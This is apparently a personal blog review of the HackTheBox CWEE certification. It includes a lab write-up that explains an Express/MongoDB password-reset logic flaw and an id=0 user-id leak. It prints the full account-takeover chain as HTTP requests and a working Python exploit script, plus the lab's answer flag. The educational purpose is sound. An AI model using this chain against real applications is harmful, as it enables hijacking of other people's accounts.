---
title: "Passing the Certified Web Exploitation Expert (CWEE)"
description: "The Good, The Bad, The Ugly: An Honest Review"
pubDate: 2026-07-04
cover: ./cover.png
tags: ["Certification", "HackTheBox", "CWEE", "Logic Flaw", "Account Takeover", "Code Review", "SAST", "JavaScript"]
---

TL;DR: CWEE's course material and modules have noteworthy value. However, the exam itself is a nightmare CTF marathon TODO
TL;DR: CWEE's course material and modules have noteworthy value. However, the exam itself is a nightmare CTF marathon: mandatory flags across 164 sections, scope creep, unrealistic exploit chains, and a 10-day format that doesn't fit anyone's life, so I'm done with HTB exams.

### What is the CWEE?

The [Certified Web Exploitation Expert (CWEE)](https://academy.hackthebox.com/preview/certifications/htb-certified-web-exploitation-expert) is HackTheBox's advanced and expert-level web application exploitation certification.

The course covers a range of topics with notable breadth and depth. Knowledge domains include:

- Advanced black box and white box penetration testing
- Security reviews of large code bases
- Web exploit development and modern exploitation techniques
- Advanced injection and deserialization attacks
- Attacking authentication mechanisms and HTTP/s requests
- Blind web attacks and advanced filter bypasses

At the time of this writing, there are only 324 users who have earned the CWEE, according to the HTB website. For context, HTB has over 4.5 million registered users.

:::image-figure
![CWEE Completed by 324 People in the World](cwee_300.png)
:::

---

### The Good

The whitebox and code review modules are where CWEE shines. They're in-depth, solid labs with good examples of failures in code and application design flaws.

In my day-to-day work, I prefer static code analysis and whitebox assessments over blackbox testing with endless blind enumeration efforts. I'd rather be swimming in source code than waiting for a directory buster to find an undocumented endpoint or Paraminer to detect a hidden parameter. So I was excited to get into the CWEE's SAST sections.

I want to share my solution for one of the [Parameter Logic Bugs](https://academy.hackthebox.com/app/module/239) sections as it stands out in my mind as a noteworthy lab.

#### Parameter Logic Bugs (Solution)

The lab is an Express and MongoDB stack, built from the included Dockerfile and served at `127.0.0.1:5000`.

Objective: From an unauthenticated position, compromise the administrator account to capture the `HTB{}` flag.

:::image-figure
![Target Application](cwee01.png)
:::


The vulnerable password reset feature is handled by one function, `resetPassword()`, in `src/src/controllers/users-controllers.js` (lines 272 to 353), and it goes wrong in two places:
- It lets a reset request arrive with no token attached
- It treats a missing token as a passed check

Routes in this application are declared in order, and `verifyToken`, the check that makes a caller prove who they are, applies only to the routes listed *below* it. Password reset sits above that line, as it must -- a user who has forgotten their password cannot log in first. The reset token is therefore the only check standing between a caller and someone else's password.

```js title="src/src/routes/users-routes.js" showLineNumbers startLineNumber=14 {3,4}
router.post("/register", createUser);
router.post("/login", login);
router.post("/details", getUserDetails);
router.post("/password/reset", resetPassword);
router.post("/password/request_reset_email", requestPasswordResetLink);

// secure private routes for content (use req.user in private controllers)
router.use(verifyToken);
router.post("/update", updateUserDetails);
```

##### Flaw #1

The function checks that the incoming request is well-formed, using a validation library called `yup`. Line 281 says the reset token has to be a 32-character hexadecimal string; line 283 says the new password has to be at least five characters. But nothing requires them to show up at all. The `.required()` on line 284 applies to the request as a whole, not to the individual fields inside it.

```js title="src/src/controllers/users-controllers.js" showLineNumbers startLineNumber=277 {5,7,8}
  const passwordResetSchema = object({
    // validate mongodb object id
    id: mixed((value) => ObjectId.isValid(value)).typeError("Invalid id"),
    // validate bcrypt hash
    token: string().matches(/[0-9a-f]{32}/i, "Invalid token"),
    // validate password
    password: string().min(5),
  }).required();
```

Reset requests sent with no token field pass validation, because nothing about the request is technically broken.

##### Flaw #2

After loading the user by `id`, the handler computes the expected reset token and compares it. Line 317 carries both halves of the problem. It reads: *if a token was supplied **and** it does not match, reject the request.* Both halves have to be true for the rejection to fire.

When no token was supplied, the first half is already false, so the application has nothing to compare, and the rejection is skipped.


```js title="src/src/controllers/users-controllers.js" showLineNumbers startLineNumber=312 {6}
  // generate password reset token based on password hash and user id
  const hashedToken = md5(`${id}:${user?.password}`);

  // verify password reset token based on password hash and user id
  // if not valid, return error
  if (token && token !== hashedToken) {
    return next({
      message: "Invalid password reset token.",
      statusCode: 403,
    });
  }
  // if valid, update password
  else {
```

That might be acceptable if skipping the check also meant skipping the reset. It does the opposite. Any request that is not rejected proceeds to the code that changes the password. Essentially, the developer wrote: *"reset the password unless someone hands me a token that is wrong."*

This is the more serious of the two flaws. The code treats success as its default and failure as the exception. A security decision has to be built the other way around: refuse by default, and proceed only on positive proof.

##### Full Chain: Administrator Account Takeover (ATO)

Here's the attack end to end, request by request.

**Step 1: Leak the victim's id.**

The reset selects an account by its MongoDB `_id`, which invites the objection that an attacker would need to know the victim's id.

> [!TIP]
> This is the exact kind of enumeration commonly leveraged during the CWEE exam. Don't expect popular tooling to find it. Instead, be prepared to use previously discovered vulnerabilities as just one step in a (probably long) exploit chain.

`getUserDetails()` looks the user up by *email* and returns the `id` from the resulting record, guarded by the checks on lines 179 and 181.

```js title="src/src/controllers/users-controllers.js" showLineNumbers startLineNumber=174 {6,8}
  try {
    user = await User.findOne({
      email,
    });

    if (!user || id === null || id === undefined || id === "") {
      throw new Error();
    } else if (id && user._id.toString() !== id) {
      throw new Error();
    }
```

Line 181 exists to stop one account from reading another's record: if the `id` in the request does not match the account found by email, reject it. The number `0` slips past it, and past the check on line 179 above it, because the two lines interpret the same value in opposite ways.

Line 179 screens out a missing `id` by listing the values that count as missing -- `null`, `undefined`, and the empty string. Zero is none of them, so the request is treated as having supplied a real id and continues.

Line 181 then asks two questions in sequence: was an id supplied, and does it disagree with the record found by email? In a plain yes-or-no test JavaScript counts zero as "no," so the first question answers itself and the comparison behind it never runs. Nothing is compared, so nothing can mismatch.

The same `0` is read as a real id by line 179 and as no id by line 181, resulting in the unauthenticated disclosure of account records, including the user's `_id`.

```text {7}
POST /api/users/details HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/json

{
  "email": "htb-admin@hackthebox.com",
  "id": 0
}
```
```text startLineNumber=1 pwned={15}
HTTP/1.1 200 OK
X-Powered-By: Express
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Content-Type, Authorization, Accept, X-Requested-With
Access-Control-Allow-Methods: GET, POST
Content-Type: application/json; charset=utf-8
Content-Length: 165
ETag: W/"a5-h5krdBwMHmjpBYyxJkszaKiiu3o"
Date: Sat, 08 Aug 2026 01:19:09 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{
  "user": {
    "id": "64f742ef9da9933e4dcdb56a",          <- LEAKED ADMIN ID
    "name": "HTB Admin",
    "username": "htb-admin",
    "email": "htb-admin@hackthebox.com",
    "registrationDate": "2023-01-01T00:00:00.000Z"
  }
}
```

**Step 2: Reset the Administrator's password.**

Feed the leaked id into the reset and drop the `token` key entirely. Flaw #1 lets the body validate without it, and Flaw #2 skips the verification guard, so the password becomes whatever the request specifies.

```text
POST /api/users/password/reset HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/json

{
  "id": "64f742ef9da9933e4dcdb56a",
  "password": "tokyoneon"
}
```
```text startLineNumber=1 {14}
HTTP/1.1 200 OK
X-Powered-By: Express
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Content-Type, Authorization, Accept, X-Requested-With
Access-Control-Allow-Methods: GET, POST
Content-Type: application/json; charset=utf-8
Content-Length: 44
ETag: W/"2c-YZkcj0fgrS+mkGqR9VHNlM9LqEc"
Date: Sat, 08 Aug 2026 01:19:09 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{
  "message": "Password updated successfully!"
}
```

**Step 3: Log in as the administrator.**

Authenticate with the new password.

```text
POST /api/users/login HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/json

{
  "email": "htb-admin@hackthebox.com",
  "password": "tokyoneon"
}
```
```text startLineNumber=1 {14,15}
HTTP/1.1 200 OK
X-Powered-By: Express
Access-Control-Allow-Origin: *
Access-Control-Allow-Headers: Content-Type, Authorization, Accept, X-Requested-With
Access-Control-Allow-Methods: GET, POST
Content-Type: application/json; charset=utf-8
Content-Length: 547
ETag: W/"223-iYsSMvLcPQ4O8/iL0AiTJSDQInQ"
Date: Sat, 08 Aug 2026 01:19:09 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6...YceBBJNBiBkmXrb9b3aRY",
  "message": "Logged in!"
}
```

Decoding the issued JWT identifies its holder as `htb-admin`, the application's administrator. The token carries an `Unlimited` subscription. The administrator JWT grants access the necessary portion of the application where the `HTB{}` flag lives.

```text startLineNumber=1 {5,9,10}
{
  "id": "64f742ef9da9933e4dcdb56a",
  "name": "HTB Admin",
  "username": "htb-admin",
  "email": "htb-admin@hackthebox.com",
  "registrationDate": "2023-01-01T00:00:00.000Z",
  "cubes": 0,
  "subscription": {
    "userId": "64f742ef9da9933e4dcdb56a",
    "subscriptionName": "Unlimited",
    "expiresAt": "2100-01-01T00:00:00.000Z"
  },
  "iat": 1786151949,
  "exp": 1786238349
}
```

> [!TIP]
> This is a good time to emphasize the importance of practice with automating attacks for the CWEE exam. Scripting attacks is an essential skill; I don't believe the exam can be completed without architecting custom automation scripts in real-time.
>
> After solving each lab manually, it is worth learning to solve the same lab in a fully automated way. Doing so provides the necessary practice for mastering exploitation with scripting languages.
>
> Below is a simple example that proxies requests through Burp, includes (sometimes necessary) HTTP request headers, and walks through each step in a systematic way while finding and printing the HTB{} flag.

> [!caution]- Click for HTB Lab Solution
>
> ```python startLineNumber=1
> # {💀} account_takeover.py {💀}
> # Full-chain + extracts the HTB{} flag
>
> import re
> import requests
> import urllib3
>
> TARGET = "http://127.0.0.1:5000"
> EMAIL = "htb-admin@hackthebox.com"
> NEW_PASSWORD = "tokyoneon"
>
> PROXIES = {
>     "http": "http://127.0.0.1:8080",
>     "https": "http://127.0.0.1:8080",
> }
>
> HEADERS = {
>     "sec-ch-ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
>     "sec-ch-ua-mobile": "?0",
>     "sec-ch-ua-platform": '"Linux"',
>     "Accept-Language": "en-US,en;q=0.9",
>     "Upgrade-Insecure-Requests": "1",
>     "User-Agent": (
>         "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
>         "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
>     ),
>     "Accept": (
>         "text/html,application/xhtml+xml,application/xml;q=0.9,"
>         "image/avif,image/webp,image/apng,*/*;q=0.8,"
>         "application/signed-exchange;v=b3;q=0.7"
>     ),
>     "Sec-Fetch-Site": "none",
>     "Sec-Fetch-Mode": "navigate",
>     "Sec-Fetch-User": "?1",
>     "Sec-Fetch-Dest": "document",
>     "Accept-Encoding": "gzip, deflate, br",
>     "Connection": "keep-alive",
>     "Content-Type": "application/json",
> }
>
> urllib3.disable_warnings()
>
> leak = requests.post(
>     TARGET + "/api/users/details",
>     headers=HEADERS,
>     json={"email": EMAIL, "id": 0},
>     proxies=PROXIES,
>     verify=False,
> )
> uid = leak.json()["user"]["id"]
> print("{💀} leaked uid for " + EMAIL + ": " + uid)
>
> reset = requests.post(
>     TARGET + "/api/users/password/reset",
>     headers=HEADERS,
>     json={"id": uid, "password": NEW_PASSWORD},
>     proxies=PROXIES,
>     verify=False,
> )
> print("{💀} password reset: " + reset.json()["message"])
>
> login = requests.post(
>     TARGET + "/api/users/login",
>     headers=HEADERS,
>     json={"email": EMAIL, "password": NEW_PASSWORD},
>     proxies=PROXIES,
>     verify=False,
> )
> token = login.json()["token"]
> print("{💀} logged in as " + EMAIL + " with password '" + NEW_PASSWORD + "'")
>
> auth_headers = dict(HEADERS)
> auth_headers["Authorization"] = "Bearer " + token
>
> requests.get(
>     TARGET + "/api/modules/1/unlock",
>     headers=auth_headers,
>     proxies=PROXIES,
>     verify=False,
> )
>
> section = requests.get(
>     TARGET + "/api/sections/1/1",
>     headers=auth_headers,
>     proxies=PROXIES,
>     verify=False,
> )
> flag = re.search(r"HTB\{[^}]+\}", section.text)
> print("[👑] flag: " + (flag.group(0) if flag else "not found"))
>
> ```
> ```text pwned={7}
> $ python3 arsenal/account_takeover.py
>
> {💀} leaked uid for htb-admin@hackthebox.com: 64f742ef9da9933e4dcdb56a
> {💀} password reset: Password updated successfully!
> {💀} logged in as htb-admin@hackthebox.com with password 'tokyoneon'
>
> [👑] flag: HTB{nu11_n07_50_50und}
> ```

##### CWEE vs SAST Tooling

I processed the vulnerable CWEE lab codebase through various static analyzers:
- Bearer
- Semgrep (with its Pro ruleset)
- CodeQL
- SonarCloud

Between them they produced 250+ findings.

| Tool | Findings | Categories |
|:---:|:---:|:---:|
| Bearer | 13 | JWT sensitive data (HIGH×2), MD5 weak password hash (HIGH×2), missing Helmet, timing discrepancy, logger leaks |
| Semgrep | 9 | Dockerfile runs as root, bcrypt hash in seed, `express-mongo-nosqli` ×7 |
| CodeQL | 74 | `insufficient-password-hash` (MD5), `missing-rate-limiting` ×35, `sql-injection` / NoSQL ×37 |
| SonarCloud | 156 | NoSQL-injection BLOCKER ×16, CORS, Express version disclosure, cognitive complexity, empty catches |

Measured against the vulnerable code, the scoreboard is unambiguous; not one SAST tool identified the vulnerabilities that led to ATO.

| Bug | Bearer | Semgrep | CodeQL | Sonar |
|:---:|:--:|:--:|:--:|:--:|
| Omit-token password reset (ATO primitive, `:317`) | ❌* | ❌ | ❌ | ❌ |
| `id=0` unauthenticated uid leak (`:179-181`) | ❌ | ❌ | ❌* | ❌* |
| Single-request bcrypt DoS (`:325-326`) | ❌ | ❌ | ❌ | ❌ |
| Uninitialized `let user;` (`:275`) | ❌ | ❌ | ❌ | ❌ |

`*` Bearer and SonarCloud landed on the right lines, but for the wrong reasons. Bearer flagged line 317 over a timing side-channel concern, not an authentication bypass. SonarCloud flagged line 181 over a maintainability concern rather than security. CodeQL's nearest-matching query, `TypeConfusionThroughParameterTampering`, returned nothing.

These results are actually expected and not a demerit on popular SAST tooling. Static analyzers excel at tracing tainted input to dangerous sinks and flagging insecure APIs and misconfigurations. An account takeover such as the one in the Parameter Logic Bugs lab leaves no trail for SAST tooling to follow.

All this to say: no one should expect SAST tools to be a cheat code during the CWEE exam.

However, the tools surfaced very real issues worth fixing. The most notable is a potential NoSQL injection that SonarCloud and CodeQL both rated severely, alongside weak MD5 hashing, permissive CORS, and missing rate-limiting.

#### Course Composition

I've heard criticism that *"CWEE is stuck on old PHP."* This isn't necessarily true.

I scraped source files referenced across all 15 CWEE modules to identify languages the labs are built in.

Take these results with a grain of salt as they're likely not the most accurate, but provide a *general* idea of the course composition. The exact counts matter less than the shape they describe.

**Measured by the source files, PHP dominates:**

| Language | Refs | Share |
|:---:|:---:|:---:|
| :badge[PHP]{style="background-color: #f87171"} | :badge[738]{style="background-color: #f87171"} | :badge[69%]{style="background-color: #f87171"} |
| JavaScript / Node | 181 | 17% |
| Java | 122 | 11% |
| .NET / C# | 15 | 1% |
| Classic ASP / CGI | 6 | <1% |

**Primary stack displayed per CWEE module:**

| Module | Stack |
|:---:|:---:|
| Abusing HTTP Misconfigurations | PHP |
| HTTP Attacks | PHP |
| Blind SQL Injection | PHP + Python tooling |
| Advanced CSRF & XSS Exploitation | PHP + browser JS |
| Modern Web Exploitation Techniques | PHP + Python |
| Introduction to Deserialization Attacks | PHP + Python pickle |
| Whitebox Attacks | PHP + Node.js |
| Intro to Whitebox Pentesting | Node.js |
| Introduction to NoSQL Injection | Node.js + MongoDB |
| Parameter Logic Bugs | Node.js / Express (the lab walked through above) |
| Advanced SQL Injections | Java (decompiled JARs) + PostgreSQL |
| Advanced Deserialization Attacks | .NET / C# (dotPeek, ILSpy) |
| Attacking Authentication Mechanisms | Protocol-level (JWT/OAuth/SAML) |
| Injection Attacks | XPath / LDAP backends |
| HTTPS & TLS Attacks | Protocol-level (OpenSSL, Java tooling) |

The tempting conclusion is that a PHP-heavy curriculum must be teaching yesterday's web. I disagree. Legacy PHP idioms like `mysql_query`, `register_globals`, and `magic_quotes` are rare or entirely absent in the course materials.

The CWEE teaches modern vulnerability classes on traditional server-rendered stacks. To be specific, the curriculum appears built on monolithic server-rendered apps, and barely touches: GraphQL and gRPC APIs, SPA front ends, serverless and container orchestration, HTTP/3, etc.

Finally, the vulnerability classes taught are current and map reasonably well to the OWASP Top 10 (2025):

| Vulnerability Class | Hits | OWASP Top 10|
|:---:|:---:|:---:|
| Prototype pollution | 110 | A08 Software or Data Integrity Failures |
| HTTP request smuggling | 95 | A06 Insecure Design |
| DNS rebinding | 85 | A01 Broken Access Control |
| Second-order attacks | 83 | A01 / A05, varies by sink |
| Web cache poisoning | 76 | A06 Insecure Design |
| SSRF | 63 | A01 Broken Access Control |
| Deserialization gadget chains | 61 | A08 Software or Data Integrity Failures |
| Race conditions / timing | 58 | A06 Insecure Design |

---

### The Bad

Now, let's get into where I think HackTheBox and CWEE fall short.

#### Mandatory Flags

A CWEE exam attempt requires capturing every flag in every single module section of the [Senior Web Penetration Tester path](https://academy.hackthebox.com/app/paths/405/details). This is mandatory and true for all HTB certifications. There are 164 sections and each section may have 1-10 flags.

:::image-figure
![Required Modules and Sections in CWEE Path](sections.png)
:::

The flag requirement felt tedious and arduous, especially for sections where I had experience already.

For example, the CWES OSINT module has a Wayback Machine section. It's extremely repetitive, requiring users to fetch arbitrary info from archived websites over and over and over and over again. One example of using the Wayback Machine would have been sufficient. Requiring 10 repetitions is equivalent to reciting the A-B-Cs multiple times before taking the MCAT exam -- kind of silly.

#### Solutions

There's a purchase tier within the HTB model that allows us to unlock a _[solutions](https://help.hackthebox.com/en/articles/12741910-academy-modules-paths#h_873062696c)_ reveal feature. Buying solutions does not always reveal flags, and each module section still requires manual completion.

This is not the cheat code or shortcut it seems if you're hoping to skip the modules and take the exam.

:::image-figure
![Show Solutions Feature](solutions.png)
:::

#### Difficulty

Frankly, the exam difficulty was unexpected by every measure. I'm not sure who it's designed for. The rumors that it's "nightmare" level are true.

Personally, I don't enjoy overly convoluted rabbit holes, especially when I know it doesn't reflect actual vulnerabilities in the wild. That's my real peeve with the difficulty. I would've appreciated more realistic scenarios over the CTF-style exploit chains.

#### Scope Creep

In a properly scoped penetration test, there's an unambiguous list of in-scope target domains and endpoints. During the exam, don't assume the entire scope has been discovered or declared upfront.

At one point, I discovered a group of subdomains which significantly multiplied the workload and testing efforts. Throughout the engagement, I kept thinking I might've missed a domain or that there were another 8 subdomains waiting for discovery. This felt daunting. The scope ambiguity came across as if the exam intentionally *hides* domains, making it feel unrealistic compared to how scoping works in real engagements.

#### Hot Take 🌶️🔥

The CWEE isn't for professional penetration testers. Contrary to the HTB website, the constant hunt for subdomains and focus on exploit chaining align better with CTF games and bug bounty programs, not any professional engagement I've been a part of.

Additionally, reporting on chained exploits doesn't emphasize root cause for each vulnerability. Real clients don't care how many vulnerabilities are chained together. That provides no practical value to them. Clients need isolated findings based on root cause to help them remediate vulnerabilities in an efficiently and prioritize way.

I think HTB should consider:

- divorcing themselves from the CTF-world with more realistic exams
- or leaning into the CTF-world and stop advertising their certifications as appropriate for professionals

Right now, they're attempting to accomplish both and it's a little muddy for me.

---

### The Ugly

This is my biggest concern with all HTB certification exams.

#### 10-Day Exams

HTB should end the 10-day exam trend they're trying to normalize. It's kind of overkill.

:::image-figure
![CWEE Exam Length: 10 Days](10days.png)
:::

To complete the CWEE, I worked on the exam for six days, went on a four-day vacation with my partner (previously planned), and used the free retake to finish. Essentially, I let the first attempt lapse because the exam didn't fit into my schedule. Exam takers shouldn't have to do this.

A 10-day exam doesn't fit into most people's lives, especially those with a full-time job and family. And and it definitely requires dedicating a personal weekend.

Because of this, there's a good chance I'll never attempt the Certified Active Directory Pentesting Expert (CAPE) exam. Which is unfortunate. But after completing the eWPTX, CWEE, CWES, and CPTS -- I'm officially done with marathon exams. Sorry, [Dimitrios Bougioukas](https://www.hackthebox.com/blog/author/Dimitris).

In my opinion, qualified by having completed many hands-on cybersecurity certifications, 10 days is out of touch with what's reasonable or necessary to test a student's technical skills. A 10-day exam goes from being technically demanding to physically exhausting.

And if exam takers legitimately fail, a retake adds another 10 days to the overall experience, making it a 20-day ordeal.

### Final Thoughts

It's important to note that the course material and exam experience are different things worth evaluating separately. Some of the course curriculum has a lot of value. Unfortunately, I don't feel the same about the exam. If you share my disinterest for marathon exams, skip it and focus on consuming the course material.

Despite its shortcomings, I'm glad I experienced the CWEE. I'm walking away from it feeling like I learned a few new tricks.

Will the CWEE advance your career and get you hired as a pentester?

Probably not, sorry.

Will it teach you 100 ways to go from `unauthenticated access` → `authentication bypass` → `client-side exploit` → `admin account takeover` → `server-side exploit` → `remote code execution`?

Yes. Without a doubt.

:::image-figure
![CWEE Completed by Tokyoneon (July 2026)](completed.png)
:::
